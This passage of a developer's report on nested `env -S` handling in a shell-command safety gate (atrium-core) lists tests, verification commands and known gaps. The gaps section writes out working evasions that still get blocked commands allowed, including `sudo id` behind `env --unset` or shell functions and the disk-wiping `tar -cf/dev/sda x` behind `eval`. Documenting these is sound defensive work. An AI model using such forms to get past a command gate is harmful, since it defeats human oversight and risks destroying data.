| `every_rule_holds_behind_nested_texts`, `the_forms_of_the_issue_are_denied`, `the_text_is_found_wherever_it_stands` | (0) `check_command_noting_cd` never calls `check_env_texts`; or `any_flag_value_device` without its new part. The first also when the 7th step of `check_in_steps` reads as before; the last also when a lone `-` ends the options |
| `the_text_is_read_as_env_reads_it` | (0) no arm for `\_` in `split_env_text`; or no `EnvRead::Unset` in `check_env_texts` |
| `an_unknown_variable_that_may_be_the_command_asks` | (0) `read_env_argv` doesn't note `opaque` |
| `a_reading_that_ends_early_asks` | (0) `break` at once for `left == 0` in `unwrap_reading_steps`; or no `STDIN_SCRIPTS` in `unknown_tok_dangerous` |
| `a_long_row_of_wrappers_hides_nothing` | every wrapper counts towards the 12 |
| `a_value_split_again_is_seen_behind_a_backslash` | no arm for a `\` before a variable in `split_env_text` |
| `a_wrapper_ends_at_the_command_it_runs` | the reading goes on past the command |
| `an_assignment_ends_the_options` | an assignment ends nothing; or `dashed` is never set |
| `a_known_folder_is_known_only_where_a_path_starts` | a folder is known anywhere in a word |
| `a_folder_is_known_only_in_the_first_command` | (3) Each alone: known also in a later command, with an assignment, or inside `{ }` or a loop; any `$…` or a `(` in the line is let through; a `=`, another `env` or `xargs` before the `env` is let through; or a later text knows them too |
| `a_variable_of_a_wrapper_may_move_the_command` | no `Unset` reading for wrappers; moved words aren't noted; or no exemption for a word that is no number. (2) `-P` counts as a number behind `xargs -n ${N}`. (4) `asks_in_doubt` isn't used behind `env`, or not for `flock`; or it is used behind every wrapper |
| `two_variables_before_the_command_are_read_apart` | no doubt at the second word; doubt at the first; or the `Unset` reading asks too (the 53 lines). (4) A whole `${X}` asks in doubt in that reading. (2) an option's value that may be the command isn't asked about |
| `in_doubt_no_blocked_command_passes` (generated: about 3,000 lines, 12 seconds; since round 4 with a variable in the place of each character of the later words) | (4) Each alone: `asks_in_doubt` isn't used behind `env`, for `flock`, or for `script`. (2) Each alone: the rule doesn't look inside a name; isn't applied behind `env`, in one reading or in both; isn't applied behind wrappers, or not in the `Unset` reading; the words behind a wrapper aren't noted; long options take a value in doubt; the text of a later `-S`, or an attached one, isn't asked about; a wrapper's numbers are trusted behind a moved command; each `env` starts without doubt; the command's own place isn't looked at; or only blank and tab are skipped before a number |
| `in_doubt_a_blocked_command_is_still_denied` (generated: about 4,000 lines, Ask or Deny, and 1,000 behind an unknown option, exact deny) | (6) Each alone: doubt in `Kept` doesn't ask; a text in `Unset` doubt doesn't; `Kept` splits no text in doubt; or `- --uA=1` is an assignment only. (5) Each alone: a long option is written out in full; `-S-S "…"` counts as plain; or an unknown option gets a second `-Z` |
| `the_lines_of_review_round_6_ask` | (6) doubt in `Kept` doesn't ask; or the `${` in the line isn't looked for |
| `a_cluster_behind_two_dashes_is_read` | (6) Each alone: `--iSx` isn't a cluster, or not in doubt; a `-` in a cluster is unknown; `env_reads_more` doesn't look at it; or `- --S=x` is an assignment only |
| `a_download_into_a_shell_is_found_in_any_reading` | (6) only the first reading of the downloader counts |
| `two_commands_that_a_variable_moves_ask_in_a_pipe` | (6) Each alone: no rule for a pipe; none for a nested command; or a wrapper's variable doesn't count |
| `in_doubt_no_row_of_options_hides_a_blocked_command` (generated: about 5,400 lines, never Allow) | (5) a word is cut at its `S` |
| `the_reading_with_the_variables_asks_in_doubt` | (6) doubt doesn't ask; or an unknown option behind a lone `-` counts as known to no build |
| `an_unknown_option_asks_only_with_a_variable` | (6) doubt in `Kept` doesn't ask. (5) Each alone: it asks without a variable; or not with one |
| `a_variable_that_may_be_a_part_of_the_name_asks` | (6) a text in `Unset` doubt doesn't ask. (5) the reading without the variables always asks in doubt. (2) the rule doesn't look inside a name; or isn't applied behind `env` or behind wrappers |
| `a_deny_rule_is_never_lost_to_the_second_reading` | the second reading may take all that is left |
| `ordinary_lines_keep_their_verdict` | (0) `\` and a blank (or `\t`) ends a word in `split_env_text` |
| `a_denied_line_stays_denied_when_the_budget_ends` | (6) the 7th step of `check_in_steps` reads as before |

In `dev/tests.rs`:

| Test | Change |
| --- | --- |
| `i109_a_text_is_split_as_env_splits_it` | a folder is known anywhere in a word; (0) no arm for `\_`, or `\` and a blank ends a word |
| `i109_the_split_words_take_the_place_of_the_text` | the reading goes on past the command. (6) `Kept` splits no text in doubt; or a variable that only a text shows isn't counted beside an unknown option. (5) in doubt a word is cut, written out or dropped |
| `i109_the_reserve_reads_nested_texts_too` | the 7th step of `check_in_steps` reads as before |
| `i109_the_cost_grows_with_the_line` | (0) `glued_splits` reads nothing. (5) it isn't used in doubt behind the end of the options. (6) it doesn't know `--iS` |
| `i109_the_new_reading_never_takes_the_budget_of_a_hit` | (0) `check_env_texts` runs before `check_as_before` |
| `i109_a_line_without_env_costs_what_it_did` | (2) the look is charged to the call; or any `$(…)` counts as an `env` |
| `i109_a_long_row_of_wrappers_is_read_through`, `i109_a_reading_that_ends_early_is_noted` | every wrapper counts towards the 12 |

**An older test changed.** `i48_steps_are_noted_only_when_one_is_left_out` asks the gate about 64 and 65 `env` before `git status`: Allow, then Ask, under Full Access. It still checks the lexer on the line with texts. It fails when `Steps::left_out` is never set, and when every wrapper counts.

## To verify
```fish
cd ../atrium-wt/issue109-nested-env
cargo test --locked -p atrium-core --test issue109_nested_env
cargo test --locked -p atrium-core --lib evaluate::dev
cargo test --locked -p atrium-core --lib lex
cargo test --locked -p atrium-core --test adversarial_m1_18
cargo clippy --locked -p atrium-core --all-targets -- -D warnings
```

At `dee553fd` these passed: 27, 51, 41 and 41 tests, and clippy and `cargo fmt --check` were clean. So did `policy`, `m1_57_follow_ups` and the other four `adversarial_*` files that use `env -S` or ordinary lines. I didn't run the full suite or Linux.

## Not covered, and doubts
- **`env --unset sudo id` runs `sudo id` on macOS** and is Allow under Full Access, on `dev` too (see Review round 6). It deserves an issue.
- **A user's own Deny rules don't see a nested command.** `env -S '-S "npm publish"'` with a Deny rule for `npm publish` is still not matched: those rules use P1's units (`lex/best_effort.rs`), which I didn't change. I read this from the code and did not test it with a rule. The brief is about the always-blocked rules, but this deserves an issue.
- **A very large set of user rules** that needs more than half of what is left, and more than the reserve, could still end in an Ask on a long `env -S` line. I haven't built such a case.
- **Some lines with one variable set and one empty ask instead of being denied**: `env -S '-u ${N} s${X}udo id'` and `env -S 'xargs -I ${T} s${X}udo id'`.
- **`env -S 'find . -exec env -S "A=${X} make" \;'`** is judged as if the inner `env` got the value whole, like the shell's `$X`.
- **The same gaps exist without `env -S`**, and are unchanged: `$'sudo' id` (and so `env -S $'sudo id'`), `{sudo,id}` (and `env {-S,'sudo id'}`), `parallel`, `watch` and `ssh h` before a command, `eval 'tar -cf/dev/sda x'`, `env -i tar -cf/dev/sda x`, `env A=1 tar -cf/dev/sda x`, and `X=sudo; $X id` (D-P003). All are Allow under Full Access.
- **`env "$(echo -S)" 'sudo id'` and `env "$(echo -i)" sudo id`** are Allow under Full Access: an option of `env` that comes from a substitution isn't read. Unchanged, but closer to this issue than the others.
- **Some shell forms hide a plain blocked command**, without any `env`: `function f { sudo id; }; f`, `repeat 2 sudo id`, `if [[ -n x ]] { sudo id }` (zsh) and `A[1]=x sudo id` are Allow under Full Access, on `dev` too. Not part of this issue, but they deserve one.
- **`HOME` could already be changed when the line starts**, by an earlier command in the same terminal. The gate sees one line, so it can't know.
- **Homebrew's `genv`** is not known as `env`.
- `rm -rf ${BUILD}/foo` in an `env -S` text is judged like `rm -rf $BUILD/foo` in the shell.
- uutils' `env` may know `${NAME:default}`. That is from memory. Such a variable counts as unknown, so it asks.
- GNU's behaviour was never run, only read.
